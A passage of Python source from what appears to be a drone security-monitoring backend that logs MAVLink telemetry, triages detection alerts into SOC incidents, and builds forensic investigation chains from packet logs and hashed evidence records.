    def _record_wire_only_log(self, meta: dict) -> None:
        """Append non-event TShark MAVLink packets (e.g. RAW_IMU, SCALED_PRESSURE) to realtime logs."""
        src_ip = str(meta.get("src_ip") or "127.0.0.1")
        src_host = self.dvd_client.resolve_host_label(src_ip) or KNOWN_HOST_LABELS.get(src_ip, "external-host")
        with self._lock:
            self._realtime_log_seq += 1
            self._state_version += 1
            self.realtime_logs.append({
                "seq": self._realtime_log_seq,
                "ts": float(meta.get("timestamp") or time.time()),
                "source": "TShark-MAVLink",
                "src_ip": src_ip,
                "src_port": int(meta.get("src_port") or 0),
                "dst_ip": str(meta.get("dst_ip") or "10.13.0.1"),
                "dst_port": int(meta.get("dst_port") or 0),
                "src_host": src_host,
                "proto": str(meta.get("proto") or "UDP"),
                "magic": str(meta.get("magic") or "0xfd"),
                "msgid": meta.get("msgid"),
                "msg_seq": meta.get("seq"),
                "raw_len": int(meta.get("raw_len") or 0),
                "sysid": int(meta.get("sysid") or 0),
                "compid": int(meta.get("compid") or 0),
                "msg_type": str(meta.get("msg_type") or "UNKNOWN"),
                "event_type": str(meta.get("msg_type") or "TELEMETRY"),
                "summary": f"{meta.get('proto', 'UDP')} {meta.get('msg_type')} ({meta.get('raw_len', 0)}B)",
                "alert_ids": [],
                "alert_rule_ids": [],
                "highest_severity": None,
                "fields": dict(meta.get("tshark_fields") or {}),
            })

    def get_realtime_logs(
        self,
        limit: int = 120,
        msg_type: Optional[str] = None,
        src_ip: Optional[str] = None,
        alerts_only: bool = False,
        since_seq: int = 0,
    ) -> dict:
        """Query the bounded realtime telemetry & TShark log ring buffer."""
        with self._lock:
            items = list(self.realtime_alert_logs) if alerts_only else list(self.realtime_logs)
        if since_seq > 0:
            items = [x for x in items if x["seq"] > since_seq]
        if msg_type:
            mt = msg_type.strip().upper()
            items = [x for x in items if (x.get("msg_type") or "").upper() == mt]
        if src_ip:
            si = src_ip.strip()
            items = [x for x in items if x.get("src_ip") == si or x.get("dst_ip") == si]
        lim = max(1, min(int(limit), 500))
        sliced = items[-lim:]
        return {
            "logs": sliced,
            "total": len(items),
            "latest_seq": self._realtime_log_seq,
        }

    def export_realtime_logs(self, fmt: str = "jsonl", **filters) -> tuple[str, str]:
        """Export realtime telemetry logs as JSONL or CSV."""
        rows = self.get_realtime_logs(limit=500, **filters)["logs"]
        if (fmt or "jsonl").lower() == "csv":
            buf = io.StringIO()
            cols = [
                "seq", "ts", "proto", "src_ip", "src_port", "src_host",
                "dst_ip", "dst_port", "sysid", "compid", "msgid", "msg_type",
                "raw_len", "alert_rule_ids", "highest_severity", "summary",
            ]
            writer = csv.DictWriter(buf, fieldnames=cols, extrasaction="ignore")
            writer.writeheader()
            for r in rows:
                row_copy = dict(r)
                row_copy["alert_rule_ids"] = "|".join(r.get("alert_rule_ids") or [])
                writer.writerow(row_copy)
            return buf.getvalue(), "text/csv"

        import json as _json
        return "\n".join(_json.dumps(r) for r in rows), "application/x-ndjson"

    def _update_telemetry(self, event: UAVEvent) -> None:
        """Update telemetry tracker from a live event."""
        t = self.telemetry
        t["last_event_time"] = event.timestamp

        is_non_fc_hb = event.event_type == "HEARTBEAT" and event.component_id not in (None, 0, 1)
        if event.system_id and not is_non_fc_hb:
            t["system_id"] = event.system_id
        if event.component_id and not is_non_fc_hb:
            t["component_id"] = event.component_id
        if event.event_type == "HEARTBEAT" and not is_non_fc_hb and event.flight_mode:
            t["flight_mode"] = event.flight_mode
        if event.event_type == "HEARTBEAT" and not is_non_fc_hb and event.armed is not None:
            t["armed"] = event.armed
        payload = event.raw_payload or {}
        # Only the fused vehicle position (GLOBAL_POSITION_INT -> GPS_POSITION)
        # defines where the vehicle is. GPS_RAW_INT carries the raw GPS antenna
        # altitude and MISSION_ITEM carries plan/home coordinates; letting
        # either overwrite the vehicle position made the displayed altitude
        # and map marker jump between different quantities.
        if (event.event_type == "GPS_POSITION" and event.position
                and "lat" in event.position and "lon" in event.position):
            t["position"] = {
                "lat": event.position["lat"],
                "lon": event.position["lon"],
                "alt": event.position.get("alt", 0.0),
            }
            t["last_position_time"] = event.timestamp
            if payload.get("time_boot_ms") is not None:
                try:
                    t["_last_boot_ms"] = max(int(t.get("_last_boot_ms") or 0), int(payload["time_boot_ms"]))
                except (TypeError, ValueError):
                    pass
            if payload.get("relative_alt") is not None:
                t["relative_alt"] = payload["relative_alt"]
            if event.velocity:
                t["velocity"] = dict(event.velocity)
        if event.event_type == "VFR_HUD":
            for key, src in (("groundspeed", "groundspeed"),
                             ("airspeed", "airspeed"),
                             ("climb_rate", "climb")):
                if payload.get(src) is not None:
                    t[key] = payload[src]
        if event.heading is not None:
            t["heading"] = event.heading
        if event.gps_quality:
            t["gps_quality"] = dict(event.gps_quality)
        if event.battery:
            t["battery"] = dict(event.battery)
        if event.attitude:
            t["attitude"] = dict(event.attitude)
        # Every UAVEvent carries the model default mission_state="IDLE"; only
        # MISSION_CURRENT (-> MISSION_STATE) actually reports the mission state.
        if event.event_type == "MISSION_STATE" and event.mission_state:
            t["mission_state"] = event.mission_state
            seq = event.mission_state[2:].lstrip("_") if event.mission_state.startswith("WP") else ""
            if seq.isdigit():
                t["current_waypoint"] = int(seq)
        if event.event_type == "HEARTBEAT" and not is_non_fc_hb:
            t["last_heartbeat_time"] = event.timestamp

    def _buffer_event(self, event: UAVEvent, source_ip: str = "127.0.0.1",
                      source_port: int = 0, source_host: str = "localhost") -> None:
        """Add event to bounded buffer (newest first)."""
        entry = {
            "event_id": event.event_id,
            "timestamp": event.timestamp,
            "event_type": event.event_type,
            "message_type": event.message_type,
            "source": event.source,
            "source_ip": source_ip,
            "source_port": source_port,
            "source_host": source_host,
            "severity": event.severity,
            "flight_mode": event.flight_mode,
            "armed": event.armed,
            "position": event.position,
            "velocity": event.velocity,
            "heading": event.heading,
            "gps_quality": event.gps_quality,
            "battery": event.battery,
            "attitude": event.attitude,
            "mission_state": event.mission_state,
            "system_id": event.system_id,
            "component_id": event.component_id,
        }
        self.event_buffer.insert(0, entry)
        if len(self.event_buffer) > self.event_buffer_max:
            self.event_buffer.pop()

    def get_telemetry(self) -> dict:
        """Return current telemetry snapshot."""
        snapshot = dict(self.telemetry)
        home = getattr(self.listener, "home_position", None) if self.listener else None
        if not home and self.tshark_stream:
            home = self.tshark_stream.home_position
        if home:
            snapshot["home"] = dict(home)
        return snapshot

    def get_events(self, limit: int = 50) -> List[dict]:
        """Return recent events (newest first)."""
        return self.event_buffer[:limit]

    def get_listener_uptime(self) -> float:
        """Return listener uptime in seconds."""
        if self.listener_start_time is None:
            return 0.0
        return time.time() - self.listener_start_time

    def get_mission_state(self) -> dict:
        """Return current mission state from the engine."""
        l3 = self.engine.level3
        pos = self.telemetry.get("position") or {}
        return {
            "mission_state": self.telemetry.get("mission_state"),
            "current_waypoint": self.telemetry.get("current_waypoint"),
            "flight_phase": self._effective_flight_phase(),
            "planned_waypoints": len(l3.planned_waypoints),
            "waypoints": [
                {"lat": wp[0], "lon": wp[1], "alt": wp[2]}
                for wp in l3.planned_waypoints
            ],
            "current_position": pos,
            "deviation_m": l3._calculate_mission_deviation(pos) if pos and "lat" in pos and "lon" in pos and l3.planned_waypoints else None,
            "in_deviation_episode": l3.in_deviation_episode,
        }

    def get_rules_status(self) -> dict:
        """Return status for all rules R001-R014."""
        from src.detection.specs import RULE_SPECS
        rules = []
        for rule_id in sorted(RULE_SPECS.keys()):
            spec = RULE_SPECS[rule_id]
            # Check if this rule has fired
            active_alerts = [a for a in self.alerts if a.rule_id == rule_id]
            last_alert = active_alerts[-1] if active_alerts else None
            rules.append({
                "rule_id": rule_id,
                "name": spec.name,
                "category": spec.category,
                "severity": spec.severity,
                "level": spec.level,
                "active": len(active_alerts) > 0,
                "alert_count": len(active_alerts),
                "last_alert_time": last_alert.timestamp if last_alert else 0.0,
                "acknowledged": any(a.alert_id in self.acknowledged_alerts for a in active_alerts),
            })
        return {"rules": rules, "total": len(rules)}

    def acknowledge_alert(self, alert_id: str) -> dict:
        """Acknowledge an alert by ID."""
        for alert in self.alerts:
            if alert.alert_id == alert_id:
                self.acknowledged_alerts.add(alert_id)
                triage = self.alert_triage.setdefault(
                    alert_id,
                    {"status": "OPEN", "analyst": None, "updated_at": time.time(), "notes": []},
                )
                if triage["status"] == "OPEN":
                    triage["status"] = "RESOLVED"
                    triage["updated_at"] = time.time()
                self._state_version += 1
                self._alert_version += 1
                return {"status": "acknowledged", "alert_id": alert_id}
        return {"status": "not_found", "alert_id": alert_id}

    def triage_alert(self, alert_id: str, status: str, analyst: str = "soc-analyst",
                     note: str = "") -> dict:
        """Update SOC triage lifecycle status and analyst notes for an alert."""
        norm_status = (status or "").strip().upper()
        if norm_status not in VALID_TRIAGE_STATUSES:
            return {"status": "invalid_status", "valid": list(VALID_TRIAGE_STATUSES)}

        target = next((a for a in self.alerts if a.alert_id == alert_id), None)
        if target is None:
            return {"status": "not_found", "alert_id": alert_id}

        now = time.time()
        triage = self.alert_triage.setdefault(
            alert_id,
            {"status": "OPEN", "analyst": None, "updated_at": now, "notes": []},
        )
        triage["status"] = norm_status
        triage["analyst"] = analyst or "soc-analyst"
        triage["updated_at"] = now
        if note and note.strip():
            triage["notes"].append({
                "timestamp": now,
                "analyst": triage["analyst"],
                "note": note.strip(),
            })

        if norm_status == "OPEN":
            self.acknowledged_alerts.discard(alert_id)
        else:
            self.acknowledged_alerts.add(alert_id)

        self._state_version += 1
        self._alert_version += 1
        return {"status": "updated", "alert_id": alert_id, "triage": dict(triage)}

    def _alert_triage_info(self, alert: SecurityAlert) -> dict:
        """Return triage record for an alert, respecting acknowledged_alerts."""
        triage = self.alert_triage.get(alert.alert_id)
        if triage is None:
            status = "RESOLVED" if alert.alert_id in self.acknowledged_alerts else "OPEN"
            return {"status": status, "analyst": None, "updated_at": alert.timestamp, "notes": []}
        return triage

    def _load_incident_enrichment(self) -> tuple[Dict[str, dict], Dict[str, int]]:
        """Read-only SQLite overlay for authoritative incident lifecycle, risk, and evidence counts."""
        db_incidents: Dict[str, dict] = {}
        ev_by_source: Dict[str, int] = {}
        try:
            with self.db.connect() as conn:
                for row in conn.execute(
                    "SELECT incident_id, status, risk_score, analyst, notes_json, evidence_ids_json, flight_session_id FROM incidents"
                ).fetchall():
                    db_incidents[row["incident_id"]] = {
                        "status": row["status"],
                        "risk_score": float(row["risk_score"] or 0.0),
                        "analyst": row["analyst"],
                        "notes": json.loads(row["notes_json"] or "[]"),
                        "evidence_ids": json.loads(row["evidence_ids_json"] or "[]"),
                        "flight_session_id": row["flight_session_id"],
                    }
                for row in conn.execute(
                    "SELECT source, COUNT(*) AS cnt FROM evidence_records WHERE artifact_type='ALERT' GROUP BY source"
                ).fetchall():
                    ev_by_source[str(row["source"])] = int(row["cnt"])
        except Exception:
            pass
        return db_incidents, ev_by_source

    def _query_evidence_for_chain(
        self,
        rule_ids: List[str],
        incident_id: Optional[str] = None,
        alert_id: Optional[str] = None,
        limit: int = 40,
    ) -> List[dict]:
        """Read-only query for SHA-256/HMAC evidence records linked explicitly or by alert/rule provenance."""
        out: List[dict] = []
        seen: set[str] = set()
        try:
            with self.db.connect() as conn:
                rows = conn.execute(
                    "SELECT evidence_id, seq, artifact_type, source, summary, payload_json, provenance_json, "
                    "payload_sha256, entry_hash, prev_hash, manifest_hmac, incident_ids_json, flight_session_id, "
                    "timestamp, timestamp_iso FROM evidence_records ORDER BY seq DESC LIMIT 400"
                ).fetchall()
                for row in rows:
                    eid = row["evidence_id"]
                    if eid in seen:
                        continue
                    inc_ids = json.loads(row["incident_ids_json"] or "[]")
                    payload = json.loads(row["payload_json"] or "{}")
                    src = str(row["source"] or "")
                    matched = False
                    if alert_id and payload.get("alert_id") == alert_id:
                        matched = True
                    elif incident_id and incident_id in inc_ids:
                        matched = True
                    elif rule_ids and src in {f"ids:{rid}" for rid in rule_ids}:
                        matched = True
                    if not matched:
                        continue
                    seen.add(eid)
                    out.append({
                        "evidence_id": eid,
                        "seq": row["seq"],
                        "artifact_type": row["artifact_type"],
                        "source": src,
                        "summary": row["summary"],
                        "alert_id": payload.get("alert_id"),
                        "rule_id": payload.get("rule_id") or (src[4:] if src.startswith("ids:") else None),
                        "payload_sha256": row["payload_sha256"],
                        "entry_hash": row["entry_hash"],
                        "prev_hash": row["prev_hash"],
                        "hmac_present": bool(row["manifest_hmac"]),
                        "incident_ids": inc_ids,
                        "flight_session_id": row["flight_session_id"] or payload.get("flight_session_id"),
                        "provenance": json.loads(row["provenance_json"] or "{}"),
                        "timestamp": row["timestamp"],
                        "timestamp_iso": row["timestamp_iso"],
                    })
                    if len(out) >= limit:
                        break
        except Exception:
            pass
        return out

    def get_soc_incidents(self, status: Optional[str] = None,
                          severity: Optional[str] = None) -> dict:
        """Correlate raw alerts into SOC incidents grouped by (drone_id, rule_id, category)."""
        cached = self._incidents_cache
        if cached is not None and cached[0] == self._alert_version:
            all_incidents = cached[1]
        else:
            from src.security.mitre_ics import get_mitre_for_rule
            db_incidents, ev_by_source = self._load_incident_enrichment()
            grouped: Dict[tuple, dict] = {}
            for alert in self.alerts:
                triage = self._alert_triage_info(alert)
                meta = RULE_SOC_META.get(alert.rule_id, {})
                spec = RULE_SPECS.get(alert.rule_id)
                key = (alert.drone_id, alert.rule_id, alert.category)

                if key not in grouped:
                    iid = f"INC-{alert.drone_id}-{alert.rule_id}"
                    grouped[key] = {
                        "incident_id": iid,
                        "drone_id": alert.drone_id,
                        "rule_id": alert.rule_id,
                        "rule_name": spec.name if spec else alert.rule_id,
                        "category": alert.category,
                        "tactic": meta.get("tactic", alert.category),
                        "technique": meta.get("technique", alert.rule_id),
                        "playbook": meta.get("playbook", alert.recommended_action),
                        "highest_severity": alert.severity,
                        "count": 0,
                        "open_count": 0,
                        "first_seen": alert.timestamp,
                        "last_seen": alert.timestamp,
                        "latest_alert_id": alert.alert_id,
                        "alert_ids": [],
                        "latest_description": alert.description,
                        "source_ips": set(),
                        "flight_session_id": (alert.supporting_data or {}).get("flight_session_id"),
                        "flight_session_ids": set(),
                        "latest_source_ip": None,
                        "latest_source_port": None,
                        "latest_source_host": None,
                        "status": triage["status"],
                        "lifecycle_status": "DETECTED",
                        "risk_score": 0.0,
                        "evidence_count": 0,
                        "mitre_ics": get_mitre_for_rule(alert.rule_id),
                        "analyst": triage.get("analyst"),
                        "notes": list(triage.get("notes") or []),
                        "_latency_sum": 0.0,
                    }

                inc = grouped[key]
                inc["count"] += 1
                if triage["status"] == "OPEN":
                    inc["open_count"] += 1
                inc["first_seen"] = min(inc["first_seen"], alert.timestamp)
                inc["last_seen"] = max(inc["last_seen"], alert.timestamp)
                inc["latest_alert_id"] = alert.alert_id
                inc["latest_description"] = alert.description
                inc["alert_ids"].append(alert.alert_id)
                sid = (alert.supporting_data or {}).get("flight_session_id")
                if sid:
                    inc["flight_session_ids"].add(str(sid))
                    inc["flight_session_id"] = str(sid)
                s_ip = (alert.supporting_data or {}).get("source_ip")
                s_port = (alert.supporting_data or {}).get("source_port")
                s_host = (alert.supporting_data or {}).get("source_host")
                if s_ip:
                    inc["source_ips"].add(s_ip)
                    inc["latest_source_ip"] = s_ip
                    inc["latest_source_port"] = s_port
                    inc["latest_source_host"] = s_host
                inc["status"] = triage["status"]
                inc["analyst"] = triage.get("analyst") or inc["analyst"]
                if triage.get("notes"):
                    inc["notes"] = list(triage["notes"])
                inc["_latency_sum"] += float(alert.detection_latency_ms or 0.0)
                if SEVERITY_RANK.get(alert.severity, 0) > SEVERITY_RANK.get(inc["highest_severity"], 0):
                    inc["highest_severity"] = alert.severity

            all_incidents = []
            for inc in grouped.values():
                count = max(inc["count"], 1)
                inc["avg_latency_ms"] = round(inc.pop("_latency_sum") / count, 3)
                inc["source_ips"] = sorted(inc["source_ips"])
                inc["flight_session_ids"] = sorted(inc["flight_session_ids"])
                default_lc = "CORRELATED" if inc["count"] >= 2 else "DETECTED"
                db_ov = db_incidents.get(inc["incident_id"])
                if db_ov:
                    inc["lifecycle_status"] = db_ov["status"] or default_lc
                    inc["risk_score"] = round(float(db_ov.get("risk_score") or 0.0), 1)
                    if db_ov["status"] in ("INVESTIGATING", "RESOLVED", "FALSE_POSITIVE"):
                        inc["status"] = db_ov["status"]
                        if db_ov["status"] != "OPEN":
                            inc["open_count"] = 0
                    inc["analyst"] = db_ov.get("analyst") or inc["analyst"]
                    if db_ov.get("notes"):
                        inc["notes"] = list(db_ov["notes"])
                    if db_ov.get("flight_session_id") and not inc["flight_session_id"]:
                        inc["flight_session_id"] = db_ov["flight_session_id"]
                    linked_ev = len(db_ov.get("evidence_ids") or [])
                else:
                    inc["lifecycle_status"] = default_lc
                    linked_ev = 0
                inc["evidence_count"] = max(linked_ev, ev_by_source.get(f"ids:{inc['rule_id']}", 0))
                all_incidents.append(inc)

            all_incidents.sort(key=lambda x: (SEVERITY_RANK.get(x["highest_severity"], 0), x["last_seen"]), reverse=True)
            self._incidents_cache = (self._alert_version, all_incidents)

        status_u = status.upper() if status else None
        sev_u = severity.upper() if severity else None
        if not status_u and not sev_u:
            return {"incidents": all_incidents, "total": len(all_incidents)}

        filtered = [
            inc for inc in all_incidents
            if (
                not status_u
                or inc["status"] == status_u
                or inc.get("lifecycle_status") == status_u
                or (status_u == "OPEN" and inc["status"] in ("OPEN", "DETECTED", "CORRELATED"))
            )
            and (not sev_u or inc["highest_severity"] == sev_u)
        ]
        return {"incidents": filtered, "total": len(filtered)}

    def _rule_detail_for(self, rule_id: str) -> dict:
        """Return full authoritative rule specification + SOC & DVD attack metadata."""
        spec = RULE_SPECS.get(rule_id)
        meta = RULE_SOC_META.get(rule_id, {})
        dvd_attacks = [dict(a) for a in DVD_ATTACK_CATALOG if a["rule_id"] == rule_id]
        if spec is None:
            return {
                "rule_id": rule_id,
                "name": rule_id,
                "tactic": meta.get("tactic", ""),
                "technique": meta.get("technique", rule_id),
                "playbook": meta.get("playbook", ""),
                "dvd_attacks": dvd_attacks,
            }
        return {
            "rule_id": spec.rule_id,
            "name": spec.name,
            "purpose": spec.purpose,
            "category": spec.category,
            "severity": spec.severity,
            "level": spec.level,
            "levels": list(spec.levels) or [spec.level],
            "base_confidence": spec.base_confidence,
            "trigger_event_types": list(spec.trigger_event_types),
            "required_fields": list(spec.required_fields),
            "optional_fields": list(spec.optional_fields),
            "algorithm": spec.algorithm,
            "thresholds": dict(spec.thresholds),
            "normal_condition": spec.normal_condition,
            "trigger_condition": spec.trigger_condition,
            "reason_codes": list(spec.reason_codes),
            "edge_cases": list(spec.edge_cases),
            "canonical_impl": spec.canonical_impl,
            "tactic": meta.get("tactic", spec.category),
            "technique": meta.get("technique", spec.rule_id),
            "playbook": meta.get("playbook", ""),
            "dvd_attacks": dvd_attacks,
        }

    def get_incident_forensics(
        self,
        incident_id: str,
        display_filter: str = "",
        log_source: str = "live",
        limit: int = 60,
    ) -> Optional[dict]:
        """Return full forensic drilldown: rule spec, triggered events/alerts, and tshark logs."""
        inc = next((i for i in self.get_soc_incidents()["incidents"] if i["incident_id"] == incident_id), None)
        if inc is None:
            return None

        matching_alerts = [
            a for a in self.alerts
            if a.drone_id == inc["drone_id"] and a.rule_id == inc["rule_id"] and a.category == inc["category"]
        ][-limit:]
        matching_alerts.reverse()

        triggered_alerts = []
        triggered_events = []
        seen_event_ids = set()
        for a in matching_alerts:
            triage = self._alert_triage_info(a)
            forensic = self.alert_forensics.get(a.alert_id) or {}
            ev_snap = forensic.get("event")
            if ev_snap and ev_snap.get("event_id") not in seen_event_ids:
                seen_event_ids.add(ev_snap.get("event_id"))
                triggered_events.append(ev_snap)
            triggered_alerts.append({
                "alert_id": a.alert_id,
                "timestamp": a.timestamp,
                "rule_id": a.rule_id,
                "category": a.category,
                "severity": a.severity,
                "confidence": a.confidence,
                "title": a.title,
                "description": a.description,
                "detection_latency_ms": a.detection_latency_ms,
                "indicators": list(a.indicators),
                "supporting_data": dict(a.supporting_data or {}),
                "reason_codes": list(forensic.get("reason_codes") or []),
                "supporting_features": dict(forensic.get("supporting_features") or {}),
                "detector_evidence": dict(forensic.get("detector_evidence") or {}),
                "trigger_event": ev_snap,
                "triage": triage,
            })

        tlog_path = self.get_mavproxy_tap().tlog_path
        pkts, active_src = self.wireshark.select_packets(
            source=log_source,
            source_ips=inc.get("source_ips") or [],
            min_ts=inc.get("first_seen"),
            max_ts=inc.get("last_seen"),
            limit=limit,
            tlog_path=tlog_path,
        )
        tshark_res = self.wireshark.dissect(pkts, display_filter=display_filter, limit=limit)
        tshark_res["source"] = active_src

        return {
            "incident": inc,
            "rule": self._rule_detail_for(inc["rule_id"]),
            "triggered_alerts": triggered_alerts,
            "triggered_events": triggered_events,
            "packet_logs": tshark_res,
        }

    def get_investigation_chain(
        self,
        incident_id: Optional[str] = None,
        alert_id: Optional[str] = None,
        session_id: Optional[str] = None,
        src_ip: Optional[str] = None,
        rule_id: Optional[str] = None,
        query: str = "",
        start_ts: Optional[float] = None,
        end_ts: Optional[float] = None,
        log_source: str = "live",
        limit: int = 80,
        include_packets: bool = True,
    ) -> dict:
        """Build a unified telemetry -> packet -> alert -> incident -> evidence investigation chain."""
        all_incs = self.get_soc_incidents()["incidents"]
        focused_inc = next((i for i in all_incs if incident_id and i["incident_id"] == incident_id), None)
        focused_alert = next((a for a in self.alerts if alert_id and a.alert_id == alert_id), None)
        if focused_alert and not focused_inc:
            focused_inc = next(
                (i for i in all_incs if i["rule_id"] == focused_alert.rule_id and i["drone_id"] == focused_alert.drone_id),
                None,
            )

        # Parse simple expression clauses (supports `field == val`, `field != val`, `field:val`, `-field:val`, keywords)
        clauses: List[tuple[str, str, str]] = []
        raw_q = (query or "").strip()
        if raw_q:
            parts = [p.strip() for p in raw_q.replace("&&", " AND ").split(" AND ") if p.strip()]
            for p in parts:
                if "==" in p:
                    k, v = p.split("==", 1)
                    clauses.append((k.strip().lower(), "eq", v.strip().strip("'\"").lower()))
                elif "!=" in p:
                    k, v = p.split("!=", 1)
                    clauses.append((k.strip().lower(), "ne", v.strip().strip("'\"").lower()))
                else:
                    for tok in p.split():
                        neg = tok.startswith("-")
                        t = tok[1:] if neg else tok
                        if ":" in t:
                            k, v = t.split(":", 1)
                            clauses.append((k.strip().lower(), "ne" if neg else "eq", v.strip().lower()))
                        elif t:
                            clauses.append(("*", "ne" if neg else "has", t.lower()))

        def _matches(fields: Dict[str, str], hay: str) -> bool:
            for k, op, v in clauses:
                if k == "*":
                    hit = v in hay
                else:
                    alias = {
                        "ip": "ip.src", "src": "ip.src", "ip.src": "ip.src", "src_ip": "ip.src",
                        "rule": "rule.id", "rule.id": "rule.id", "rule_id": "rule.id",
                        "sev": "severity", "severity": "severity",
                        "msg": "mavlink.msg", "type": "mavlink.msg", "mavlink.msg": "mavlink.msg",
                        "mode": "flight.mode", "flight.mode": "flight.mode",
                        "session": "flight.session", "flight.session": "flight.session",
                        "sysid": "mavlink.sysid", "mavlink.sysid": "mavlink.sysid",
                        "status": "status",
                    }.get(k, k)
                    actual = fields.get(alias, "").lower()
                    hit = (v == actual) if op in ("eq", "ne") and alias in ("severity", "mavlink.sysid", "rule.id", "status") else (v in actual)
                    if alias == "ip.src" and not hit:
                        hit = v in fields.get("ip.src", "").lower()
                if op in ("eq", "has") and not hit:
                    return False
                if op == "ne" and hit:
                    return False
            return True

        eff_rule_ids = [rule_id] if rule_id else ([focused_inc["rule_id"]] if focused_inc else [])
        eff_ips = [src_ip] if src_ip else (list(focused_inc.get("source_ips") or []) if focused_inc else [])
        eff_session = session_id or (focused_inc.get("flight_session_id") if focused_inc and not alert_id else None)

        matched_alerts = []
        for a in self.alerts:
            if start_ts and a.timestamp < start_ts:
                continue
            if end_ts and a.timestamp > end_ts:
                continue
            if focused_inc and a.rule_id != focused_inc["rule_id"]:
                continue
            if rule_id and a.rule_id != rule_id:
                continue
            sd = a.supporting_data or {}
            a_ip = str(sd.get("source_ip") or "")
            a_sid = str(sd.get("flight_session_id") or "")
            if src_ip and a_ip != src_ip:
                continue
            if session_id and a_sid != session_id:
                continue
            fmap = {
                "ip.src": a_ip,
                "rule.id": a.rule_id,
                "severity": a.severity,
                "mavlink.msg": str(sd.get("message_type") or sd.get("event_type") or ""),
                "flight.mode": str(sd.get("flight_mode") or ""),
                "flight.session": a_sid,
                "mavlink.sysid": str(sd.get("system_id") or ""),
            }
            if clauses and not _matches(fmap, f"{a.alert_id} {a.rule_id} {a.description} {a_ip}".lower()):
                continue
            matched_alerts.append(a)

        matched_alerts.sort(key=lambda x: x.timestamp, reverse=True)

        # Build telemetry window from ring buffer
        with self._lock:
            log_snapshot = list(self.realtime_logs)

        matched_logs = []
        win_min = start_ts
        win_max = end_ts
        if focused_alert and not win_min and not win_max:
            win_min = focused_alert.timestamp - 3.0
            win_max = focused_alert.timestamp + 3.0
        elif focused_inc and not win_min and not win_max:
            win_min = max(0.0, float(focused_inc["first_seen"]) - 3.0)
            win_max = float(focused_inc["last_seen"]) + 3.0

        for entry in log_snapshot:
            ets = float(entry.get("ts") or 0.0)
            if win_min and ets < win_min:
                continue
            if win_max and ets > win_max:
                continue
            e_ip = str(entry.get("src_ip") or "")
            if src_ip and e_ip != src_ip:
                continue
            if eff_ips and focused_inc and e_ip not in eff_ips and not entry.get("alert_rule_ids"):
                continue
            if clauses:
                efmap = {
                    "ip.src": e_ip,
                    "rule.id": " ".join(entry.get("alert_rule_ids") or []),
                    "severity": str(entry.get("highest_severity") or "INFO"),
                    "mavlink.msg": str(entry.get("msg_type") or ""),
                    "mavlink.sysid": str(entry.get("sysid") or ""),
                }
                if not _matches(efmap, f"{e_ip} {entry.get('msg_type')} {entry.get('summary')}".lower()):
                    continue
            matched_logs.append(entry)

        # Build 24-bucket dual-series histogram across full available window (so user sees spikes)
        hist_ts_vals = [float(x.get("ts") or 0.0) for x in log_snapshot] + [a.timestamp for a in self.alerts]
        if start_ts and end_ts and end_ts > start_ts:
            h_min, h_max = float(start_ts), float(end_ts)
        elif hist_ts_vals:
            h_min, h_max = min(hist_ts_vals), max(hist_ts_vals)
            if h_max - h_min < 10.0:
                h_min = h_max - 10.0
        else:
            now_ts = time.time()
            h_min, h_max = now_ts - 60.0, now_ts

        n_buckets = 24
        step = max((h_max - h_min) / n_buckets, 0.5)
        buckets = [
            {
                "idx": idx,
                "start_ts": round(h_min + idx * step, 3),
                "end_ts": round(h_min + (idx + 1) * step, 3),
                "telemetry_count": 0,
                "alert_count": 0,
                "critical_count": 0,
            }
            for idx in range(n_buckets)
        ]
        for entry in log_snapshot:
            ets = float(entry.get("ts") or 0.0)
            if h_min <= ets <= h_max:
                bi = min(n_buckets - 1, max(0, int((ets - h_min) / step)))
                buckets[bi]["telemetry_count"] += 1
        for a in self.alerts:
            if h_min <= a.timestamp <= h_max:
                bi = min(n_buckets - 1, max(0, int((a.timestamp - h_min) / step)))
                buckets[bi]["alert_count"] += 1
                if a.severity == "CRITICAL":
                    buckets[bi]["critical_count"] += 1

        # Build SPI facets from current alert + telemetry pool
        def _top_counts(values: List[str], top_n: int = 6) -> List[dict]:
            counts: Dict[str, int] = {}
            for val in values:
                if val:
                    counts[val] = counts.get(val, 0) + 1
            return [{"value": k, "count": v} for k, v in sorted(counts.items(), key=lambda kv: kv[1], reverse=True)[:top_n]]

        facets = {
            "ip.src": _top_counts([str((a.supporting_data or {}).get("source_ip") or "") for a in matched_alerts] + [str(e.get("src_ip") or "") for e in matched_logs]),
            "rule.id": _top_counts([a.rule_id for a in matched_alerts]),
            "severity": _top_counts([a.severity for a in matched_alerts]),
            "mavlink.msg": _top_counts([str(e.get("msg_type") or "") for e in matched_logs]),
            "flight.session": _top_counts([str((a.supporting_data or {}).get("flight_session_id") or "") for a in matched_alerts]),
        }

        # Filter live incidents list; also surface SQLite-persisted incidents (read-only) so
        # analysts still see prior triaged incidents and SHA-256 evidence after a server restart.
        matched_incs = [
            inc for inc in all_incs
            if (not incident_id or inc["incident_id"] == incident_id)
            and (not rule_id or inc["rule_id"] == rule_id)
            and (not src_ip or src_ip in (inc.get("source_ips") or []))
            and (not session_id or session_id in (inc.get("flight_session_ids") or []) or inc.get("flight_session_id") == session_id)
        ]

        persisted_incs: List[dict] = []
        live_ids = {i["incident_id"] for i in all_incs}
        try:
            from src.security.mitre_ics import get_mitre_for_rule
            _, ev_by_source = self._load_incident_enrichment()
            for row in self.incidents_mgr.list_incidents(limit=100):
                if row["incident_id"] in live_ids:
                    continue
                prid = str(row.get("primary_rule_id") or "")
                spec = RULE_SPECS.get(prid)
                legacy_st = "OPEN" if row["status"] in ("DETECTED", "CORRELATED") else row["status"]
                p_inc = {
                    "incident_id": row["incident_id"],
                    "drone_id": row.get("drone_id", "UAV-01"),
                    "rule_id": prid,
                    "rule_name": spec.name if spec else str(row.get("title") or prid),
                    "category": row.get("category", "UNKNOWN"),
                    "tactic": row.get("tactic", ""),
                    "technique": row.get("technique", ""),
                    "playbook": row.get("playbook", ""),
                    "highest_severity": row.get("highest_severity", "MEDIUM"),
                    "count": int(row.get("alert_count") or 0),
                    "open_count": int(row.get("alert_count") or 0) if legacy_st == "OPEN" else 0,
                    "first_seen": float(row.get("first_seen") or 0.0),
                    "last_seen": float(row.get("last_seen") or 0.0),
                    "latest_alert_id": (row.get("alert_ids") or [""])[-1] if row.get("alert_ids") else "",
                    "alert_ids": list(row.get("alert_ids") or []),
                    "latest_description": (row.get("timeline") or [{}])[0].get("detail") or f"Persisted incident for {prid}",
                    "avg_latency_ms": 0.0,
                    "source_ips": list(row.get("source_ips") or []),
                    "flight_session_id": row.get("flight_session_id"),
                    "flight_session_ids": [row["flight_session_id"]] if row.get("flight_session_id") else [],
                    "status": legacy_st,
                    "lifecycle_status": row["status"],
